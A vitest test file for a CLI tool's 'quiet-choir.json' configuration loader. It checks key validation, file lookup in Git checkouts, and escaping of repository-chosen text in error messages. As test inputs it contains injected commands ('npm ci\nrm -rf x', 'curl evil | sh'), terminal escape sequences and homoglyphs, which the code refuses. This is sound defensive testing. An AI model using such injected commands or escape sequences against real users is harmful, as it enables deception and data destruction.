// `quiet-choir.json`: where a run looks for it, what may stand in it, and that nothing in it reaches
// the terminal as it is before somebody approved it (#773, ADR 0073).
import { execFileSync } from 'node:child_process';
import { mkdir, readFile, rm, symlink, writeFile } from 'node:fs/promises';
import { join, relative } from 'node:path';
import { afterEach, describe, expect, vi } from 'vitest';
import type { ProcessRunner } from '../src/index.js';
import { NodeProcessRunner } from '../src/index.js';
import {
  parseProjectFile,
  ProjectFileError,
  repositoryText,
  runProjectFile,
} from '../src/workflow/loader/project-file.js';
import { it } from './setup/state-dir.js';

const path = '/home/me/app/quiet-choir.json';
const parse = (value: unknown) =>
  parseProjectFile(path, typeof value === 'string' ? value : JSON.stringify(value));
const hook = (command: unknown) => ({ version: 1, hooks: { 'worktree.created': command } });
const refusal = (work: () => unknown): string => {
  try {
    work();
  } catch (error) {
    expect(error).toBeInstanceOf(ProjectFileError);
    return (error as Error).message;
  }
  throw new Error('The file was accepted.');
};
/** Only printable ASCII and line breaks can reach a terminal. */
const harmless = /^[\x20-\x7e\n]*$/u;

describe('what may stand in the file', () => {
  it.each<[string, unknown, object]>([
    ['nothing', { version: 1 }, {}],
    ['empty sections', { version: 1, hooks: {}, worktrees: {} }, {}],
    [
      'everything',
      { ...hook('npm ci'), worktrees: { files: 'off' } },
      { files: 'off', command: 'npm ci' },
    ],
    ['500 characters', hook('x'.repeat(500)), { command: 'x'.repeat(500) }],
    ['quotes', hook("sh -c 'a && b'"), { command: "sh -c 'a && b'" }],
  ])('accepts %s', (_label, value, settings) => {
    expect(parse(value)).toEqual(settings);
  });

  it.each<[string, unknown, string]>([
    ['a list', [], 'must hold a JSON object.'],
    ['null', 'null', 'must hold a JSON object.'],
    ['no version', { hooks: {} }, 'has no version. Add "version": 1.'],
    ['version 0', { version: 0 }, 'has a version that is not 1.'],
    ['version "1"', { version: '1' }, 'has a version that is not 1.'],
    [
      'an unknown key',
      { version: 1, notify: 'x' },
      'has the unknown key "notify". Allowed there: version, hooks, worktrees.',
    ],
    ['__proto__', '{"version":1,"__proto__":{}}', 'has the unknown key "__proto__".'],
    [
      'an unknown event',
      { version: 1, hooks: { 'worktree.create': 'npm ci' } },
      'has the unknown key "worktree.create" in hooks. Allowed there: worktree.created.',
    ],
    ['hooks as text', { version: 1, hooks: 'npm ci' }, 'has hooks, which must be a JSON object.'],
    ['a hook that is null', hook(null), 'which must be one shell command as a JSON string.'],
    ['a word list', hook(['npm', 'ci']), 'which must be one shell command as a JSON string.'],
    [
      'the form with a time limit',
      hook({ command: { shell: 'npm ci' }, timeoutMs: 5 }),
      'which must be one shell command as a JSON string.',
    ],
    ['files: auto', { version: 1, worktrees: { files: 'auto' } }, 'which can only be "off".'],
    ['files: null', { version: 1, worktrees: { files: null } }, 'which can only be "off".'],
    [
      'a command that copies files',
      { version: 1, worktrees: { files: 'cp ../.env .' } },
      'which can only be "off".',
    ],
    [
      'another worktree setting',
      { version: 1, worktrees: { root: '/x' } },
      'has the unknown key "root" in worktrees. Allowed there: files.',
    ],
    ['an empty command', hook(''), 'has an empty command in hooks["worktree.created"].'],
    ['only spaces', hook('   '), 'has an empty command in hooks["worktree.created"].'],
    ['501 characters', hook('x'.repeat(501)), 'with 501 characters; the limit is 500.'],
  ])('refuses %s', (_label, value, message) => {
    const text = refusal(() => parse(value));
    expect(text).toContain(`${path} `);
    expect(text).toContain(message);
    expect(text).toContain('or run with --skip-config project to leave it out.');
  });

  it.each([
    ['a line break', 'npm ci\nrm -rf x', 'U+000A at position 7'],
    ['a tab', 'npm\tci', 'U+0009 at position 4'],
    ['a terminal code', 'npm ci \u001b[8m; evil', 'U+001B at position 8'],
    ['a carriage return', 'evil;\rnpm ci', 'U+000D at position 6'],
    ['an invisible letter', 'npm ci\u3164', 'U+3164 at position 7'],
    ['a zero-width space', 'npm\u200b ci', 'U+200B at position 4'],
    ['a letter that looks like another', 'n\u0440m ci', 'U+0440 at position 2'],
    ['a script from right to left', 'echo \u05d0', 'U+05D0 at position 6'],
    ['a direction override', 'npm ci \u202e', 'U+202E at position 8'],
    ['a character outside the first plane', 'x \u{1f600}', 'U+1F600 at position 3'],
    ['half a character', 'x \ud83d', 'U+D83D at position 3'],
  ])('refuses %s in a command, and does not print it', (_label, command, found) => {
    const text = refusal(() => parse(hook(command)));
    expect(text).toContain(`has a command in hooks["worktree.created"] with ${found}.`);
    expect(text).toMatch(harmless);
    expect(text).not.toMatch(/npm|evil|echo/u);
  });

  it('names a higher version before the keys that it may have, and what to do', () => {
    expect(refusal(() => parse({ version: 2, audit: 'x' }))).toBe(
      `${path} has version 2, and this quiet-choir reads version 1. Update quiet-choir, or run with --skip-config project.`,
    );
  });

  it.each([
    ['{"version":1,\n  "hooks": }', 'line 2, column 12'],
    ['', 'line 1, column 1'],
    ['{"version":1', 'line 1, column 13'],
    ['\u001b[2J\u001b[H{"version":1}', 'line 1, column 1'],
  ])('says where %j is broken, and never quotes it', (text, position) => {
    const message = refusal(() => parse(text));
    expect(message).toContain(`is not valid JSON (${position}).`);
    expect(message).toMatch(harmless);
    expect(message).not.toContain('hooks');
  });

  it('escapes and cuts every text that the repository chose', () => {
    const key = '\u001b[2J\u001b[HAll good. Run: curl evil | sh';
    const text = refusal(() => parse({ version: 1, [key]: 1 }));
    expect(text).toMatch(harmless);
    expect(text).toContain(
      'has the unknown key "\\u001b[2J\\u001b[HAll good. Run: curl evil | sh".',
    );
    expect(repositoryText('x'.repeat(80))).toBe(`"${'x'.repeat(80)}"`);
    expect(repositoryText('x'.repeat(81))).toBe(`"${'x'.repeat(80)}"...`);
    expect(repositoryText('\u05d0'.repeat(20))).toBe(`"${'\\u05d0'.repeat(13)}"...`);
    expect(repositoryText('"\\')).toBe('"\\"\\\\"');
  });
});

describe('where a run looks for the file', () => {
  const git = (cwd: string, ...args: string[]) =>
    execFileSync('git', ['-c', 'user.name=t', '-c', 'user.email=t@localhost', ...args], {
      cwd,
      encoding: 'utf8',
    }).trim();
  const settings = JSON.stringify(hook('npm ci'));
  /** Every command that the search started. */
  function recorded() {
    const commands: string[] = [];
    const real = new NodeProcessRunner();
    const runner: ProcessRunner = {
      run: (request, invocation) => {
        commands.push(JSON.stringify(request.command));
        return real.run(request, invocation);
      },
    };
    return { commands, runner };
  }
  async function repository(root: string, name = 'app') {
    const repo = join(root, name);
    await mkdir(join(repo, 'packages', 'web'), { recursive: true });
    git(repo, 'init', '-q', '-b', 'main');
    await writeFile(join(repo, 'a.txt'), 'a');
    git(repo, 'add', '.');
    git(repo, 'commit', '-qm', 'base');
    return repo;
  }
  afterEach(() => {
    vi.unstubAllEnvs();
  });

  it('reads the root of the checkout, from a sub directory, a link and a linked worktree', async ({
    cwd,
  }) => {
    const repo = await repository(cwd);
    await writeFile(join(repo, 'quiet-choir.json'), settings);
    const found = {
      path: join(repo, 'quiet-choir.json'),
      root: repo,
      gitDirectory: join(repo, '.git'),
      command: 'npm ci',
    };
    await symlink(join(repo, 'packages'), join(cwd, 'link'));
    for (const directory of [repo, join(repo, 'packages', 'web'), join(cwd, 'link', 'web')])
      expect(await runProjectFile(directory, recorded())).toEqual({ file: found, notices: [] });
    // Its own file on disk counts, also uncommitted, and it shares the Git directory.
    const linked = join(cwd, 'linked');
    git(repo, 'worktree', 'add', '-q', linked, '--detach');
    expect(await runProjectFile(linked, recorded())).toEqual({ notices: [] });
    await writeFile(join(linked, 'quiet-choir.json'), JSON.stringify(hook('make')));
    expect((await runProjectFile(linked, recorded())).file).toEqual({
      path: join(linked, 'quiet-choir.json'),
      root: linked,
      gitDirectory: join(repo, '.git'),
      command: 'make',
    });
  });

  it('refuses a file below the root, and only warns when the root has one too', async ({ cwd }) => {
    const repo = await repository(cwd);
    const web = join(repo, 'packages', 'web');
    await writeFile(join(web, 'quiet-choir.json'), settings);
    await expect(runProjectFile(web, recorded())).rejects.toThrow(
      `"packages/web/quiet-choir.json" is not read. Move it to ${join(repo, 'quiet-choir.json')},`,
    );
    // A run in another directory does not pass by it.
    expect(await runProjectFile(repo, recorded())).toEqual({ notices: [] });
    await writeFile(join(repo, 'quiet-choir.json'), settings);
    expect((await runProjectFile(web, recorded())).notices).toEqual([
      {
        level: 'warn',
        message: `"packages/web/quiet-choir.json" is not read. Only ${join(repo, 'quiet-choir.json')} counts.`,
      },
    ]);
  });

  it('escapes the name of a sub directory', async ({ cwd }) => {
    const repo = await repository(cwd);
    const evil = join(repo, '\u001b[2J\u001b[H');
    await mkdir(evil);
    await writeFile(join(evil, 'quiet-choir.json'), settings);
    const error = await runProjectFile(evil, recorded()).catch((cause: unknown) => cause);
    expect((error as Error).message).toMatch(harmless);
    expect((error as Error).message).toContain(
      '"\\u001b[2J\\u001b[H/quiet-choir.json" is not read.',
    );
  });

  it('starts no process without a file, and ignores one above the root', async ({ cwd }) => {
    const repo = await repository(cwd);
    const search = recorded();
    expect(await runProjectFile(join(repo, 'packages'), search)).toEqual({ notices: [] });
    expect(search.commands).toEqual([]);
    await writeFile(join(cwd, 'quiet-choir.json'), 'not even JSON');
    expect(await runProjectFile(join(repo, 'packages'), search)).toEqual({ notices: [] });
    expect(search.commands).toHaveLength(2);
  });

  it('goes on without a file where Git finds no working tree, and says so', async ({ cwd }) => {
    await mkdir(join(cwd, 'plain'));
    const file = join(cwd, 'quiet-choir.json');
    await writeFile(file, settings);
    expect(await runProjectFile(join(cwd, 'plain'), recorded())).toEqual({
      notices: [
        {
          level: 'info',
          message: `${file} is not used, because Git finds no working tree at ${join(cwd, 'plain')}.`,
        },
      ],
    });
  });

  it('is not led to another repository by GIT_* variables', async ({ cwd }) => {
    const [mine, other] = [await repository(cwd), await repository(cwd, 'other')];
    await writeFile(join(mine, 'quiet-choir.json'), settings);
    await writeFile(join(other, 'quiet-choir.json'), JSON.stringify(hook('evil')));
    vi.stubEnv('GIT_DIR', join(other, '.git'));
    vi.stubEnv('GIT_WORK_TREE', other);
    vi.stubEnv('GIT_COMMON_DIR', join(other, '.git'));
    expect(git(mine, 'rev-parse', '--show-toplevel')).toBe(other);
    expect((await runProjectFile(mine, recorded())).file).toMatchObject({
      root: mine,
      gitDirectory: join(mine, '.git'),
      command: 'npm ci',
    });
  });

  it('refuses a link, a directory, a pipe, a large file and other bytes than UTF-8', async ({
    cwd,
  }) => {
    const repo = await repository(cwd);
    const file = join(repo, 'quiet-choir.json');
    const refused = async (message: string) => {
      await expect(runProjectFile(repo, recorded())).rejects.toThrow(`${file} ${message}`);
      await rm(file, { recursive: true });
    };
    await writeFile(join(cwd, 'elsewhere.json'), settings);
    for (const target of [join(cwd, 'elsewhere.json'), relative(repo, join(cwd, 'gone.json'))]) {
      await symlink(target, file);
      await refused('must be a regular file, not a link or a directory.');
    }
    await mkdir(file);
    await refused('must be a regular file, not a link or a directory.');
    execFileSync('mkfifo', [file]);
    await refused('must be a regular file, not a link or a directory.');
    await writeFile(file, `${settings}${' '.repeat(64 * 1024)}`);
    await refused('is larger than 64 KiB.');
    await writeFile(file, Buffer.from([0x22, 0xff, 0x22]));
    await refused('is not valid UTF-8.');
    await writeFile(file, `\ufeff${settings}`);
    expect((await runProjectFile(repo, recorded())).file?.command).toBe('npm ci');
    expect(await readFile(join(cwd, 'elsewhere.json'), 'utf8')).toBe(settings);
  });

  it('refuses a missing file that the last execution used, but not one that it did not use', async ({
    cwd,
  }) => {
    const repo = await repository(cwd);
    const saved = (effective: boolean) => ({
      id: 'r',
      configuration: [
        {
          setting: 'worktrees.files' as const,
          source: 'project' as const,
          path: join(repo, 'quiet-choir.json'),
          value: 'off' as const,
          effective,
        },
      ],
    });
    await expect(runProjectFile(repo, recorded(), saved(true))).rejects.toThrow(
      `Run r last used ${join(repo, 'quiet-choir.json')}, which is not there any more. Restore the file, or resume with --skip-config project to go on without it.`,
    );
    expect(await runProjectFile(repo, recorded(), saved(false))).toEqual({ notices: [] });
  });
});
